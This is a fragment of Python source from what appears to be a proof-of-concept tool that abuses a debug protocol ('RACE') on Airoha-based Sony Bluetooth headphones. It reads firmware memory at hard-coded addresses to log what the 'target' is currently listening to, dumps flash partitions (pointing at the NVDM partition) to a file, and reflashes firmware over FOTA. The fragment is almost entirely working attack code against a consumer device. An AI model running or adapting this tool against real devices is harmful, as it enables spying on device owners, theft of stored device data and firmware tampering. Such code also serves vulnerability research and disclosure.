    elif (
        bv
        == "mt2822x_evkMT2822_SDK_Sony-ER69_mdr14_c42sp_12024/09/18 18:58:55 GMT +08:00"
    ):
        t = await _read_media_attr(dumper, 0x14238C98)
        al = await _read_media_attr(dumper, 0x14238CA0)
        ar = await _read_media_attr(dumper, 0x14238C88)
        gen = await _read_media_attr(dumper, 0x14238CA4)
        logging.info("Your target is currently listening to:")
        logging.info(f"\tTrack: {t}")
        logging.info(f"\tAlbum: {al}")
        logging.info(f"\tArtist: {ar}")
        logging.info(f"\tGenre: {gen}")
    elif (
        bv
        == "mt2822x_evkMT2822_SDK_Sony-ER69_mdr14_c42sp_12024/06/28 13:44:31 GMT +08:00"
    ):
        data = await dumper.dump(0x14238DB0, 0x100)
        parts = data.split(b"\x02")[1:5]
        m = ["Track", "Album", "Artist", "Genre"]
        logging.info("Your target is currently listening to:")
        for i, part in enumerate(parts):
            plen = part[0]
            logging.info(f"\t{m[i]}: {part[1 : plen + 1].decode('utf8')}")
            if len(part) > plen + 1 and part[plen + 1] == 0x01:
                break
    else:
        logging.error(
            "Sorry, we don't know this buildversion. We don't support unknown versions."
        )


async def command_dump_partition(r: RACE, outfile: str):
    if not outfile:
        logging.error("Please specify an outfile to dump the NVDM partition to.")
        sys.exit(1)

    logging.info("Reading partition table:")
    pt_dumper = RACEFlashDumper(r, 0x0, 0x1000)
    pt = await pt_dumper.dump()

    partitions = parse_partition_table(pt)
    logging.info("\nPartition Table")
    logging.info("===================")
    for idx, (addr, size, ptype) in enumerate(partitions):
        logging.info(
            f"Partition {idx:2}: Address = 0x{addr:08X}, Length = 0x{size:08X}, Type = {ptype}"
        )
    logging.info("\n\x1b[3mHint: The NVDM partition is usually in partition 6\x1b[0m\n")

    chosen = -1
    while chosen >= len(partitions) or chosen < 0:
        chosen = int(input("Which partition would you like to dump?\n"))

    ptaddr, ptsize, _ = partitions[chosen]
    logging.info(f"Dumping partion {chosen} at 0x{ptaddr:08X}")

    dumper = RACEFlashDumper(r, ptaddr, ptsize)
    if outfile:
        with open(outfile, "wb") as f:
            await dumper.dump(fd=f)
    else:
        outbuf = await dumper.dump()
        hexdump(outbuf)


async def command_fota(
    r: RACE, fota_file: str, dont_reflash: bool, chunks_per_write: int
):
    f = FOTAUpdater(r, chunks_per_write)
    if fota_file is None and dont_reflash is False:
        logging.error(
            color("Error! FOTA File is required when --dont-reflash is not set!", "red")
        )
        return
    await f.update(fota_file, not dont_reflash)
